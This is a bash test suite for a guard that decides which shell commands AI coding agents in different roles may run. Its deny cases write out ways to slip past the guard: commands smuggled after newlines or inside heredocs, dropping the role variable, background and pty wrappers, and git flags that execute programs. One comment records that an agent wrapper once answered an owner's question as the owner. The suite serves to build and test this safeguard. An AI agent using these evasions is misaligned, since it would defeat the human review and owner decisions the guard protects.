    assert_eq "$(jq -r .block <<<"$out")" true || { echo "broken omp guard let through: $c"; rm -rf "$R"; return 1; }
    assert_contains "$(jq -r .reason <<<"$out")" "forge review verdict" || { rm -rf "$R"; return 1; }
  done
  assert_eq "$(_OMP_HOOK="$hook" CEL_ROOT="$R" CEL_ROLE=solo _omp_guard /tmp 'ls -la')" null || { rm -rf "$R"; return 1; }
  out="$(_OMP_HOOK="$hook" CEL_ROOT="$R" CEL_ROLE=member _omp_guard /tmp 'ls -la')"
  assert_eq "$(jq -r .block <<<"$out")" true || { rm -rf "$R"; return 1; }
  rm -rf "$R"
}

# --- a newline is a command separator, as bash reads it -----------------------
# Every adapter (claude hook, omp/pi, OpenCode via guard-classify.sh) hands the
# classifier the tool call's command text as it is, newlines included; the
# guard reads a newline the way bash does. A command led by a newline is a
# command: one probe per class of rule, the `$'..\n..'` forms bash -c runs as
# well, and the keywords a multi-line script puts in front of a command.
test_a_command_after_a_newline_is_a_command() {
  local c
  for c in $'true\ngh pr merge 3' $'echo ok\n  gh -R a/b pr merge 5' "bash -c \$'true\\ngh pr merge 3'" \
           "bash -c \$'true\\x0agh pr merge 3'" $'bash -c "true\ngh pr merge 3"' $'sh -c \'true\ngh pr merge 3\'' \
           $'bash <<EOF\ngh pr merge 3\nEOF' $'cat <<EOF | bash\ngh pr merge 3\nEOF' \
           $'if true\nthen gh pr merge 3\nfi' $'git status # don\'t\ngh pr merge 3' $'true \\\n&& gh pr merge 3' \
           $'cat > f <<EOF\nx\nEOF\ngh pr merge 3' $'cat > f <<EOF\n$(gh pr merge 3)\nEOF' \
           $'true\ncurl -XPOST http://forgejo.internal/api/v1/repos/o/r/pulls/3/merge' $'true\ncel agent start core' \
           $'true\ncel solo review widget#7 approved --head x --by me'; do
    _deny "$(guard_classify solo "$c")" "solo: $c" || return 1
  done
  _deny "$(guard_classify core $'true\ncel solo land widget#7')" 'core lands' || return 1
  for c in $'git checkout main\ngit commit -m x' $'git checkout main\ngit reset --hard origin/x' \
           $'gh pr edit 12 --add-label x\ngh pr merge 12' $'true\nrm repos/widget/x.ts'; do
    _deny "$(guard_classify orchestrator "$c")" "orchestrator: $c" || return 1
  done
  _team_ws
  for c in $'git status\ngit push origin main' $'true\nrm ../../team.json' $'true\ngh pr merge 3' \
           $'true\ncel agent start member --team login --member x' $'rex ls\nrex kill S'; do
    _deny "$(_builder guard_classify member "$c")" "builder: $c" || { rm -rf "$T"; return 1; }
  done
  for c in $'ls\ngit commit -m x' $'ls\nrm team.json' $'ls\necho x > events.jsonl'; do
    _deny "$(_ro guard_classify member "$c")" "qa: $c" || { rm -rf "$T"; return 1; }
  done
  rm -rf "$T"
  # the one-off covers a command it leads, not one on the line after it
  ! guard_override_honoured solo $'CEL_GUARD_ALLOW_ONCE=1\ngh pr merge 3' || { echo "override led only a newline"; return 1; }
  _deny "$(guard_classify solo $'CEL_GUARD_ALLOW_ONCE=1\ngh pr merge 3')" 'override line' || return 1
  guard_override_honoured solo $'CEL_GUARD_ALLOW_ONCE=1 git commit -m x\ngit push' || { echo "override refused its own line"; return 1; }
}
# ...but a line inside a heredoc, a quoted string or a comment is data, not a
# command: none of these runs what its body spells.
test_heredoc_and_quoted_bodies_are_data() {
  local c
  for c in $'cat > f <<\'EOF\'\ngh pr merge 3\nEOF' $'cat > f <<EOF\ngh pr merge 3\ncel agent start core\nEOF' \
           $'cat > f <<-EOF\n\tgh pr merge 3\n\tEOF' $'cat > f <<"EOF"\ndon\'t gh pr merge 3\nEOF\necho done' \
           $'git commit -m "line1\ngh pr merge 3"' $'git commit -m \'line1\ngh pr merge 3\'' \
           "git commit -m \$'line1\\ngh pr merge 3'" $'git commit -F - <<\'EOF\'\nfix\n\ngh pr merge 3\nEOF' \
           $'git commit -m "$(cat <<\'EOF\'\nfix: x\n\ngh pr merge 3\nEOF\n)"' $'git status # ; gh pr merge 3' \
           $'cat > f <<\'EOF\'\ngh pr review 5 --approve\nEOF' $'git commit -m "x\ngh pr review 5 -a"'; do
    assert_eq "$(guard_classify solo "$c")" allow || { echo "solo refused: $c"; return 1; }
  done
  for c in $'cat > .cel/notes.md <<\'EOF\'\ngh pr merge 3\ngit push origin main\nrm repos/widget/x.ts\nEOF' \
           $'cel inbox send root "done\ngit push origin main"' $'cel inbox send root "$(cat <<\'EOF\'\nmerged; gh pr merge 3\nEOF\n)"'; do
    assert_eq "$(guard_classify orchestrator "$c")" allow || { echo "orchestrator refused: $c"; return 1; }
  done
  _team_ws
  assert_eq "$(_builder guard_classify member $'cat > notes.txt <<\'EOF\'\ngit push origin main\nrm ../../team.json\nEOF')" allow \
    || { echo "builder refused a heredoc"; rm -rf "$T"; return 1; }
  assert_eq "$(_ro guard_classify member $'cat > artifacts/qa/r.md <<\'EOF\'\ngit commit -m x\nrm team.json\nEOF')" allow \
    || { echo "qa refused a heredoc"; rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# A LINE IS JUDGED COMMAND BY COMMAND, and its verdict is the strictest of
# them: a sanctioned command (`cel ...`, `gh pr comment|review ...`) allows
# itself, never the commands chained or written after it.
test_each_command_in_a_line_is_judged_on_its_own() {
  local role push c
  for role in orchestrator root core; do
    push='git push origin main'; [ "$role" != root ] || push='git -C repos/widget push origin main'
    for c in "$push && cel fleet" "cel fleet && $push" 'cel fleet; gh pr merge 3' 'gh pr comment 3 -b x; gh pr merge 3' \
             "$push"$'\ncel fleet' $'cel fleet\n'"$push" $'cel fleet\ngh pr merge 3' $'gh pr comment 3 -b x\ngh pr merge 3' \
             'bash -c "cel fleet; gh pr merge 3"' 'cel inbox send x "$(gh pr merge 3)"'; do
      _deny "$(guard_classify "$role" "$c")" "$role: $c" || return 1
    done
    for c in 'cd /x && cel fleet' 'cel inbox send root "status; git push later"' 'gh pr comment 3 --body "a; gh pr merge 3"' \
             'cel fleet | jq .' 'cel-linear state WG-1 "In Progress" && cel fleet' 'timeout 30 /home/x/bin/cel fleet'; do
      assert_eq "$(guard_classify "$role" "$c")" allow || { echo "$role refused: $c"; return 1; }
    done
  done
}
# The three adapters hand the classifier the same text and get the same
# verdict: the claude hook (JSON on stdin), omp/pi (its extension) and
# OpenCode's guard-classify.sh (argv, tools/opencode/runtime.mjs).
test_every_adapter_reads_a_newline_as_a_separator() {
  _gws
  CEL_ROLE=solo _hook "$T/repos/widget" Bash '{"command":"true\ngh pr merge 3"}' \
    && { echo "claude hook allowed a newline-led merge"; rm -rf "$T"; return 1; }
  assert_contains "$HOOK_ERR" "cel pr land" || { rm -rf "$T"; return 1; }
  CEL_ROLE=solo _hook "$T/repos/widget" Bash '{"command":"cat > f <<'"'"'EOF'"'"'\ngh pr merge 3\nEOF"}' \
    || { echo "claude hook refused a heredoc: $HOOK_ERR"; rm -rf "$T"; return 1; }
  local out
  out="$(CEL_ROLE=solo _omp_guard "$T/repos/widget" $'true\ngh pr merge 3')"
  assert_eq "$(jq -r .block <<<"$out")" true || { echo "omp allowed a newline-led merge"; rm -rf "$T"; return 1; }
  assert_eq "$(CEL_ROLE=solo _omp_guard "$T/repos/widget" $'cat > f <<\'EOF\'\ngh pr merge 3\nEOF')" null || { rm -rf "$T"; return 1; }
  out="$(CEL_ROLE=solo bash "$CEL_ROOT/tools/hooks/guard-classify.sh" command "$T/repos/widget" $'true\ngh pr merge 3')"
  _deny "$out" 'guard-classify.sh: newline-led merge' || { rm -rf "$T"; return 1; }
  out="$(bash "$CEL_ROOT/tools/hooks/guard-classify.sh" command "$T/repos/widget" $'cel fleet\ngh pr merge 3')"
  _deny "$out" 'guard-classify.sh: orchestrator merge after cel' || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# Review of #283: a heredoc's delimiter spelled $'EOF' or $"EOF" (bash ends
# the body at EOF), legacy $[...] arithmetic and a [...] subscript (no
# heredoc at all), and a body read by anything but a data sink - an
# interpreter, a pipe into one or into `$SHELL`, a loop that runs its lines,
# a file written and then run. Each runs the `git push` / `gh pr merge` on its
# later lines; an orchestrator is refused all of them.
test_heredoc_edges_and_non_sink_readers_are_commands() {
  local c
  for c in $'cat <<$\'EOF\'\nx\nEOF\ngit push\n$EOF' $'cat <<$"EOF"\nx\nEOF\ngit push\n$EOF' $'echo $[1<<2]\ngit push\n2]' \
           $'x[1<<2]=3\ngit push\n2]=3' $'echo $((1<<2))\ngit push' $'(( x = 1 << 2 ))\ngit push' \
           $'let x=1 x<<=2\ngit push\n=2\ngh pr merge 3' \
           $'python3 <<EOF\nimport os; os.system("git push")\ngit push\nEOF' $'perl <<EOF\ngh pr merge 3\nEOF' \
           $'node <<EOF\ngit push\nEOF' $'cat <<EOF | node\ngit push\nEOF' $'cat <<EOF | $SHELL\ngit push\nEOF' \
           $'cat <<EOF | while read l; do $l; done\ngit push\nEOF' $'cat <<EOF |\nbash\ngit push\nEOF' \
           $'cat <<EOF >x; chmod +x x; ./x\ngit push\nEOF' $'cat > run.sh <<\'EOF\'\ngit push\nEOF\nbash run.sh' \
           $'tee /tmp/r.sh <<EOF\ngh pr merge 3\nEOF\nsource /tmp/r.sh'; do
    _deny "$(guard_classify orchestrator "$c")" "orchestrator: $c" || return 1
  done
  # data sinks, and arithmetic that is only arithmetic, stay allowed
  for c in $'cat <<EOF | tee .cel/x.md | wc -l\ngit push\nEOF' $'cat <<EOF | while read l; do echo "$l"; done\ngit push\nEOF' \
           $'jq . <<EOF\n{"a":"git push"}\nEOF' $'cel inbox send root - <<\'EOF\'\ngh pr merge 3\nEOF' 'echo $[1+2]' 'echo $((1<<2))'; do
    assert_eq "$(guard_classify orchestrator "$c")" allow || { echo "orchestrator refused: $c"; return 1; }
  done
  for c in $'gh pr create --title x --body-file - <<\'EOF\'\ngh pr merge 3\nEOF' $'git commit -F - <<\'EOF\'\nx\ngh pr merge 3\nEOF'; do
    assert_eq "$(guard_classify solo "$c")" allow || { echo "solo refused: $c"; return 1; }
  done
}
# A CLASSIFIER THAT DOES NOT FINISH refuses the call in every adapter: a
# command long enough to outrun the guard is never waved through. (OpenCode's
# is tools/opencode/runtime.test.mjs.)
test_a_guard_timeout_fails_closed_in_every_adapter() {
  _gws
  local R; R="$(mktemp -d)"; mkdir -p "$R/lib" "$R/tools/hooks"
  printf '. %q\n' "$CEL_ROOT/lib/guard.sh" > "$R/lib/guard.sh"
  printf 'exec sleep 30\n' > "$R/tools/hooks/guard-classify.sh"
  CEL_ROOT="$R" CEL_GUARD_TIMEOUT=1 CEL_ROLE=solo _hook "$T/repos/widget" Bash '{"command":"ls"}' \
    && { echo "claude hook let a timed-out call through"; rm -rf "$T" "$R"; return 1; }
  assert_contains "$HOOK_ERR" "did not finish" || { rm -rf "$T" "$R"; return 1; }
  local out
  out="$(_OMP_HOOK="$CEL_ROOT/tools/hooks/orchestrator-guard.omp.ts" CEL_ROOT="$R" CEL_GUARD_TIMEOUT=1 CEL_ROLE=solo _omp_guard /tmp 'ls')"
  assert_eq "$(jq -r .block <<<"$out")" true || { echo "omp let a timed-out call through"; rm -rf "$T" "$R"; return 1; }
  assert_contains "$(jq -r .reason <<<"$out")" "did not finish" || { rm -rf "$T" "$R"; return 1; }
  rm -rf "$T" "$R"
}

# AN OWNER QUESTION IS ANSWERED BY A PERSON (spec C4). The builders and
# coordinators never answer or drop one; they still ask, list and withdraw
# their own. Core keeps relaying (cel decide itself refuses it on a routed
# question), and a person's own shell (`other`) is untouched.
test_agents_do_not_answer_or_drop_owner_questions() {
  _team_ws
  local role c
  for role in solo orchestrator root; do
    for c in 'cel decide answer 1791100000000000001 1' 'cel decide drop 1791100000000000001 --why moot' \
             'cel decide answer 1791100000000000001 --text yes --by sam' 'sleep 1; cel decide drop 1 --why x' \
             $'true\ncel decide answer 1 1'; do
      case "$(guard_classify "$role" "$c")" in "deny an agent does not answer or drop an owner question"*) ;;
        *) echo "$role allowed: $c"; rm -rf "$T"; return 1;; esac
    done
    for c in 'cel decide ask --title t --context c --topic qa' 'cel decide todo --title t --happened h --action a' \
             'cel decide list --mine' 'cel decide withdraw 1 --why done' 'cel decide confirm 1'; do
      assert_eq "$(guard_classify "$role" "$c")" allow || { echo "$role refused: $c"; rm -rf "$T"; return 1; }
    done
  done
  case "$(ROLE=product _ro guard_classify member 'cel decide answer 1 1')" in "deny an agent does not answer"*) ;;
    *) echo "a member answered"; rm -rf "$T"; return 1;; esac
  case "$(CEL_ROLE=lead guard_classify orchestrator 'cel decide drop 1 --why x')" in "deny an agent does not answer"*) ;;
    *) echo "a lead dropped"; rm -rf "$T"; return 1;; esac
  assert_eq "$(guard_classify core 'cel decide answer 1 1')" allow || { rm -rf "$T"; return 1; }
  # core files a to-do for the owner as it files a question (cel decide refuses it the answer)
  assert_eq "$(guard_classify core 'cel decide todo --title t --happened h')" allow || { rm -rf "$T"; return 1; }
  assert_eq "$(guard_classify other 'cel decide answer 1 1')" allow || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}

# WHATEVER WRAPS IT. An agent that sheds its role on the way (env -u
# CEL_ROLE, unset, setsid, nohup or a background job, bash -c) is still an
# agent answering: refused to every builder and coordinator, and core's
# relay is the plain line only. No agent posts to the dashboard's decisions
# API, which answers as the owner's person; reading its code stays open.
test_agents_do_not_answer_or_drop_owner_questions_whatever_wraps_it() {
  _team_ws
  local role c r="CEL""_ROLE"
  local -a wrapped=(
    "env -u $r cel decide answer 1791100000000000001 1"
    "/usr/bin/env -u $r /home/x/bin/cel decide drop 1 --why moot"
    'setsid -f cel decide answer 1 1' "setsid env -u $r cel decide drop 1 --why x"
    'nohup cel decide answer 1 1 &' 'nohup cel decide answer 1 --text yes >/dev/null 2>&1 &'
    "bash -c 'cel decide answer 1 1'" "sh -c 'unset $r; cel decide drop 1 --why x'"
    "env -u $r setsid -f nohup bash -c 'cel decide answer 1 1' &"
    '(setsid bash -c "cel decide answer 1 --text yes" &)' "unset $r; cel decide answer 1 1")
  for role in solo orchestrator root core; do
    for c in "${wrapped[@]}"; do
      case "$(guard_classify "$role" "$c")" in
        "deny an agent does not answer or drop an owner question"*|"deny core relays the owner's word as itself"*) ;;
        *) echo "$role allowed: $c"; rm -rf "$T"; return 1;; esac
    done
    for c in "curl -s -X POST -H 'x-cel-csrf: t' -d '{\"id\":\"1\",\"action\":\"answer\",\"option\":1}' http://127.0.0.1:7770/api/decide" \
             "python3 -c 'import urllib.request as u; u.urlopen(\"http://127.0.0.1:7770/api/decide\", b\"{}\")'"; do
      case "$(guard_classify "$role" "$c")" in "deny the dashboard's decisions API"*) ;;
        *) echo "$role posted to the decisions API: $c"; rm -rf "$T"; return 1;; esac
    done
    assert_eq "$(guard_classify "$role" 'grep -n api/decide tools/dash/server.mjs')" allow || { rm -rf "$T"; return 1; }
  done
  case "$(CEL_ROLE=lead guard_classify orchestrator "nohup cel decide answer 1 1 &")" in "deny an agent does not answer"*) ;;
    *) echo "a lead answered in the background"; rm -rf "$T"; return 1;; esac
  # core's plain relay, redirected or chained, still stands
  assert_eq "$(guard_classify core 'cel decide answer 1 1 2>&1 && cel decide list')" allow || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}

# A TERMINAL IS NOT A PERSON, AND THE INTERNALS ARE CEL'S. No agent role -
# core included - runs cel decide answer|drop under a pty wrapper (script,
# socat, expect, unbuffer, a python or perl pty), or sources lib/decide.sh /
# lib/decide_bridge.sh, or calls a _decide_* function, however the line is
# wrapped: `bash -c '. lib/decide.sh; _decide_answer_as_owner <id> --option 1
# x'` once recorded an answer as the owner via Focus Flow. Reading the code
# and running the suite stay open.
test_agents_get_no_pty_wrapped_answer_and_no_decide_internals() {
  _team_ws
  local role c
  local -a ptys=(
    "script -qec 'cel decide answer 1 1' /dev/null" "socat - EXEC:'cel decide answer 1 1',pty,setsid,ctty"
    "expect -c 'spawn cel decide drop 1 --why x; interact'" 'unbuffer cel decide answer 1 1'
    "python3 -c 'import pty,os; pty.spawn([\"cel\",\"decide\",\"answer\",\"1\",\"1\"])'"
    "perl -MIO::Pty -e 'system(\"cel decide answer 1 1\")'"
    "setsid -f python3 -c 'import os,pty; os.fork() or pty.spawn([\"/bin/bash\",\"-c\",\"cel decide answer 1 1\"])'")
  local -a internals=(
    "bash -c '. lib/decide.sh; _decide_answer_as_owner 1791100000000000001 --option 1 x'"
    'source /home/x/celestial/lib/decide.sh && _decide_close a b' '. ./lib/decide_bridge.sh'
    '_decide_answer_as_owner 1 --option 1 x' "sh -c 'source lib/decide.sh; _decide_via answer'")
  for role in solo orchestrator root core; do
    for c in "${ptys[@]}"; do
      case "$(guard_classify "$role" "$c")" in
        "deny a terminal is not a person"*) ;;
        "deny an agent does not answer"*) [ "$role" != core ] || { echo "core: $c"; rm -rf "$T"; return 1; } ;;
        *) echo "$role allowed: $c"; rm -rf "$T"; return 1;; esac
    done
    for c in "${internals[@]}"; do
      case "$(guard_classify "$role" "$c")" in "deny cel decide's internals"*) ;;
        *) echo "$role allowed: $c"; rm -rf "$T"; return 1;; esac
    done
    for c in 'grep -n _decide_answer_as_owner lib/decide.sh' 'bash tests/run.sh decide.test.sh' \
             "echo 'decide: drop the old script'"; do
      assert_eq "$(guard_classify "$role" "$c")" allow || { echo "$role refused: $c"; rm -rf "$T"; return 1; }
    done
  done
  rm -rf "$T"
}

# A FORCED REX UPGRADE IS THE OWNER'S ORDER. No agent role - core and a
# reviewer included - runs cel agent rex-upgrade --force (or the old cel
# sessions spelling), however the line wraps it, nor sets the round's own
# switch, CEL_REX_UPGRADE_FORCE, on any line. --check, reading the code and a
# message that only quotes the line stay open; a person's own shell is
# untouched.
test_agents_do_not_force_a_rex_upgrade_or_set_its_switch() {
  _team_ws
  local role c v
  local -a force=(
    'cel agent rex-upgrade --force' 'cel sessions rex-upgrade --force' '/home/x/celestial/bin/cel agent rex-upgrade --force'
    'cel --workspace w agent rex-upgrade --force' 'env -u CEL_ROLE cel agent rex-upgrade --force'
    "bash -c 'cel agent rex-upgrade --force'" 'setsid -f cel agent rex-upgrade --force' 'nohup cel agent rex-upgrade --force &'
    'systemd-run --user --scope cel agent rex-upgrade --force' 'echo --force | xargs cel agent rex-upgrade'
    "python3 -c 'import subprocess; subprocess.run([\"cel\",\"agent\",\"rex-upgrade\",\"--force\"])'"
    'CEL_REX_UPGRADE_FORCE=1 cel steward --step rex_upgrade' 'export CEL_REX_UPGRADE_FORCE=1'
    'env CEL_REX_UPGRADE_FORCE=1 /usr/bin/true' 'declare -x CEL_REX_UPGRADE_FORCE=1' 'export CEL_REX_UPGRADE_FORCE')
  for role in solo orchestrator root core member; do
    for c in "${force[@]}"; do
      v="$(guard_classify "$role" "$c")"
      case "$v" in deny*) ;; *) echo "$role allowed: $c"; rm -rf "$T"; return 1;; esac
    done
    for c in 'cel agent rex-upgrade --check' 'grep -n rex-upgrade lib/rex.sh' 'git push --force-with-lease=x:y origin x' \
             "cel inbox send root 'please run cel agent rex-upgrade --force' --kind blocked"; do
      v="$(guard_classify "$role" "$c")"
      case "$v" in "deny forcing a Rex upgrade"*) echo "$role refused: $c"; rm -rf "$T"; return 1;; esac
    done
  done
  case "$(CEL_ROLE=reviewer guard_classify other 'bash -c "cel agent rex-upgrade --force"')" in
    "deny forcing a Rex upgrade"*) ;; *) echo 'a reviewer forced a rex upgrade'; rm -rf "$T"; return 1;; esac
  assert_eq "$(unset CEL_ROLE; guard_classify other 'cel agent rex-upgrade --force')" allow || { rm -rf "$T"; return 1; }
  rm -rf "$T"
}
# A REVIEWER JUDGES; IT CHANGES NOTHING IT JUDGES. Every CEL_ROLE=reviewer -
# the plain reviewer, an extra (--focus) one and a QA agent (--qa) alike -
# reads, records its own verdict, mails, comments and runs the change in a
# preview; it never writes a repository, merges, lands, changes a PR's state
# or the box's, or starts an agent, and no one-off override lets it. git and
# cel are ALLOWLISTS for it: read verbs only, whatever global options lead.
# And it is the launch role that decides, wherever the reviewer stands.
_RV_DENY=( 'git commit -m fix' 'git push origin HEAD:CEL-x' 'git -C /tmp/r push' 'git checkout -b x' 'git worktree add /tmp/x'
  'git reset --hard origin/main' 'bash -c "git push"' '/usr/bin/git push --force'
  'git --no-pager push origin HEAD:main' 'git -P push origin HEAD:main' 'git --bare push' 'git --git-dir /x push'
  'git --work-tree=/x --no-replace-objects push' 'git pull origin main' 'git fetch origin x:main' 'git fetch origin +main'
  'git fetch --force origin main' 'git fetch -f origin' 'git fetch --upload-pack=/tmp/x origin' 'git update-ref refs/heads/main HEAD'
  'git branch newb' 'git config user.name x' 'git remote set-url origin x' 'git symbolic-ref HEAD refs/heads/x'
  'git -c core.pager=x log' 'git --config-env=core.pager=X log' 'git stash' 'git tag v1' 'git merge x' 'git apply p' 'git am p'
  'gh pr merge 3 --squash' 'gh -R o/r pr merge 3' 'gh pr close 3' 'gh pr ready 3' 'gh pr edit 3 --title x' 'gh pr checkout 3'
  'gh pr create --title x' 'gh repo delete o/r' 'gh release create v1' 'gh workflow run x' 'gh run rerun 5'
  'gh api -X PUT repos/o/r/pulls/3/merge' 'tea pr merge 3' 'curl -X PUT https://forgejo.internal/api/v1/repos/o/r/pulls/3/merge'
  'cel solo land widget#3' 'cel --workspace w solo land widget#3' 'cel forge pr merge widget#3' 'cel forge pr close widget#3'
  'cel forge pr ready widget#3' 'cel forge pr create widget' 'cel forge run rerun widget 5'
  'cel agent start reviewer --repo widget --pr 3' 'cel agent start solo --product widget' 'cel team add login qa' 'cel team close login'
  'cel afk on' 'cel release celestial 1.0.0' 'cel update' 'cel learn add x' 'cel mode widget solo' 'cel decide ask --title x'
  'cel decide answer x y' 'cel decide drop x' 'cel ws up plane' 'cel ws sync plane' 'cel gc' 'cel gateway rotate' 'cel setup'
  'cel agent start core' 'cel agent stop reviewer widget#3' 'cel serve adopt 123' 'cel steward run' 'cel spike promote x'
  'herdr agent start x' 'herdr agent prompt x hi' 'herdr pane close p1' 'herdr pane send-text p1 x' 'herdr worktree create x'
  'git switch --detach 0123456789abcdef0123456789abcdef01234567' 'git checkout 0123456789abcdef0123456789abcdef01234567'
  'cel review sync --head 0123456789abcdef0123456789abcdef01234567' 'cel review sync && git push origin HEAD:main'
  'CEL_GUARD_ALLOW_ONCE=1 git push origin HEAD:x' 'CEL_GUARD_ALLOW_ONCE=1 cel solo land widget#3' )
_RV_ALLOW=( 'git fetch origin main' 'git fetch origin' 'git diff origin/main...HEAD' 'git log --oneline -5' 'git show HEAD:README.md'
  'git status' 'git --no-pager log -3' 'git diff --stat' 'git -P show HEAD' 'git rev-parse HEAD' 'git ls-files'
  'git cat-file -p HEAD' 'git blame lib/x.sh' 'git grep foo' 'git merge-base HEAD origin/main' 'git describe --tags'
  'git range-diff a...b' 'git for-each-ref refs/heads' 'git show-ref' 'git --version' 'git'
  'cel' 'cel help' 'cel version' 'cel status' 'cel fleet' 'cel profiles' 'cel budget' 'cel box budget --json' 'cel host budget --json'
  'cel forge pr view widget#3 --json' 'cel forge pr checks widget#3' 'cel forge pr reviews widget#3' 'cel forge run logs widget 15'
  'cel inbox read' 'cel inbox send widget-orch "PR #3 review: run git push after git commit --amend"'
  'cel solo review widget#3 approved --head 0123456789abcdef0123456789abcdef01234567 --by widget-pr-3-qa-browser --qa browser'
  'cel solo approvals widget#3' 'cel serve preview widget#3 --qa browser --head 0123456789abcdef0123456789abcdef01234567'
  'cel serve preview widget#3 --qa browser --stop' 'cel serve preview --list' 'cel serve list' 'cel decide list' 'cel learn list' 'cel review sync'
  'gh pr comment 3 --body x' 'gh pr review 3 --comment -b x' 'gh pr view 3' 'gh pr diff 3' 'gh pr checks 3' 'gh api repos/o/r/pulls/3'
  'herdr agent list' 'npx playwright screenshot http://localhost:4600 /tmp/x.png' 'bun test' 'ls -la' )
# The same cases for every role a reviewer may stand as, one test per role
# (each alone stays well inside the per-test limit on a loaded box).
_rv_judges_as() { # <role>
  local c role="$1"
  for c in "${_RV_DENY[@]}"; do
    if CEL_ROLE=reviewer guard_override_honoured "$role" "$c"; then echo "a reviewer's one-off override honoured: $c"; return 1; fi
    _deny "$(CEL_ROLE=reviewer guard_classify "$role" "$c")" "reviewer standing as $role: $c" || return 1
  done
  for c in "${_RV_ALLOW[@]}"; do
    assert_eq "$(CEL_ROLE=reviewer guard_classify "$role" "$c")" allow || { echo "reviewer standing as $role refused: $c"; return 1; }
  done
}
test_a_reviewer_judges_and_changes_nothing_as_other() { _rv_judges_as other; }
test_a_reviewer_judges_and_changes_nothing_as_root() { _rv_judges_as root; }
test_a_reviewer_judges_and_changes_nothing_as_orchestrator() { _rv_judges_as orchestrator; }
test_a_reviewer_judges_and_changes_nothing_as_solo() { _rv_judges_as solo; }
test_a_reviewer_judges_and_changes_nothing_as_core() { _rv_judges_as core; }
test_a_reviewer_judges_and_changes_nothing_as_member() { _rv_judges_as member; }
test_a_reviewer_judges_and_changes_nothing() {
  local c
  # a reviewer under a workspace is still a reviewer, not that workspace's root
  local T; T="$(mktemp -d)"; cp "$CEL_ROOT/tests/fixtures/ws-alpha/workspace.yaml" "$T/"; mkdir -p "$T/repos/widget"
  for c in 'git push origin HEAD:main' 'cel solo land widget#3'; do
    _deny "$(CEL_ROLE=reviewer guard_classify "$(CEL_ROLE=reviewer guard_role_of "$T")" "$c")" "reviewer in a workspace: $c" || { rm -rf "$T"; return 1; }
  done
  rm -rf "$T"
  # the product's agent keeps its doors: a solo agent still pushes and lands
  assert_eq "$(CEL_ROLE=solo guard_classify solo 'git push -u origin HEAD')" allow || return 1
  assert_eq "$(CEL_ROLE=solo guard_classify solo 'cel solo land widget#3')" allow || return 1
  CEL_ROLE= guard_override_honoured other 'CEL_GUARD_ALLOW_ONCE=1 git push' || { echo "a person's one-off override refused"; return 1; }
}
# A REVIEWER MOVES ITS OWN CHECKOUT TO THE PR'S CURRENT HEAD with `cel review
# sync` (lib/review.sh), the one door: no other role runs it, wherever it
# stands, and no launch role but reviewer opens it.
test_review_sync_is_a_reviewers_alone() {
  local role c who
  for role in other root orchestrator solo core member; do
    assert_eq "$(CEL_ROLE=reviewer guard_classify "$role" 'cel review sync')" allow || { echo "a reviewer standing as $role refused cel review sync"; return 1; }
    assert_eq "$(CEL_ROLE=reviewer guard_classify "$role" 'cd ~/.local/state/cel/reviews/widget-pr-3 && cel review sync')" allow || { echo "a reviewer standing as $role refused cd && cel review sync"; return 1; }
    for who in '' solo member lead; do
      for c in 'cel review sync' 'cd /tmp/x && cel review sync' 'cel review'; do
        _deny "$(CEL_ROLE="$who" guard_classify "$role" "$c")" "CEL_ROLE=$who standing as $role: $c" || return 1
      done
    done
  done
  # the rule reads the command, not a word in it: other cel commands that
  # name a review stay what they were
  assert_eq "$(CEL_ROLE=solo guard_classify solo 'cel solo approvals widget#3')" allow || return 1
  assert_eq "$(CEL_ROLE=solo guard_classify solo 'cel inbox send widget-pr-3-review "pushed abc - re-review; run cel review sync"')" allow || return 1
}
# A READ VERB IS NOT A READ WHEN ITS FLAGS WRITE OR RUN. diff, log, show,
# range-diff and grep stay a reviewer's, but not the flags that write a file
# (--output), run a program or pager (--ext-diff, --textconv, --filters,
# grep -O/--open-files-in-pager, --show-signature, git -p/--paginate,
# --help, git help <topic>) or change config (fetch --set-upstream,
# --upload-pack) - in every spelling: separate or attached argument,
# clustered short options, quoted, and the abbreviations parse-options takes.
_RV_FLAG_DENY=( 'git diff --output=/tmp/x' 'git diff --output /tmp/x' 'git log -p --output=x' 'git log --output x'
  'git show --output=x HEAD' 'git range-diff --output=x a...b' 'git diff --ou=x' 'git diff "--output=x"' "git diff '--output' x"
  'git diff --out""put=x' 'git diff \--output=x' 'git log --outp=x'
  'git grep -Ovim foo' 'git grep -O vim foo' 'git grep -O foo' 'git grep -iO foo' 'git grep -nOless foo'
  'git grep --open-files-in-pager foo' 'git grep --open-files-in-pager=vim foo' 'git grep --open-f foo'
  'git cat-file --textconv HEAD:f' 'git cat-file --filters HEAD:f' 'git cat-file --textc HEAD:f' 'git cat-file --filt HEAD:f'
  'git diff --textconv' 'git log -p --textconv' 'git show --textconv HEAD' 'git blame --textconv f' 'git grep --textconv x'
  'git diff --ext-diff' 'git log -p --ext-diff' 'git show --ext-diff' 'git range-diff --ext-diff a...b' 'git diff --ext'
  'git -c diff.external=x diff' 'git -cdiff.external=x diff' 'git -c core.pager=x log'
  'git fetch --upload-pack=x origin' 'git fetch --upload-pack x origin' 'git fetch --upload-p=x origin' 'git fetch --upl x origin'
  'git fetch --set-upstream origin main' 'git fetch --set-up origin main'
  'git log --show-signature' 'git show --show-signature HEAD' 'git log --show-sig'
  'git -p log' 'git --paginate log' 'git -p diff' 'git log --help' 'git --help' 'git diff --help' 'git help log' 'git help -w log'
  'git help --web log' 'git help -i log' 'git help -m log' 'git help --man log' )
_RV_FLAG_ALLOW=( 'git diff origin/main...HEAD' 'git diff --stat origin/main...HEAD' 'git diff --text a b' 'git diff -a'
  'git diff --no-ext-diff' 'git diff --no-textconv' 'git log -p -3' 'git log -p --stat' 'git log --format=%H%x09%s -5'
  'git log --pretty=format:%h' 'git show HEAD' 'git show --stat HEAD' 'git show HEAD:README.md' 'git range-diff a...b'
  'git range-diff --stat a...b' 'git grep -n foo' 'git grep -in foo' 'git grep -e foo -- lib' 'git grep --count foo'
  'git cat-file -p HEAD' 'git cat-file -t HEAD' 'git rev-list --filter=blob:none HEAD' 'git diff -Oorder.txt'
  'git diff --output-indicator-new=+' 'git log -- --output=x' 'git log -h' 'git help' 'git help -a' 'git help -g'
  'git fetch origin main' 'git fetch --prune origin' 'git --no-pager log -p' 'git -P diff' )
test_a_reviewer_reads_without_flags_that_write_or_run() {
  local c
  for c in "${_RV_FLAG_DENY[@]}"; do
    _deny "$(CEL_ROLE=reviewer guard_classify other "$c")" "reviewer flag: $c" || return 1
  done
  for c in "${_RV_FLAG_ALLOW[@]}"; do
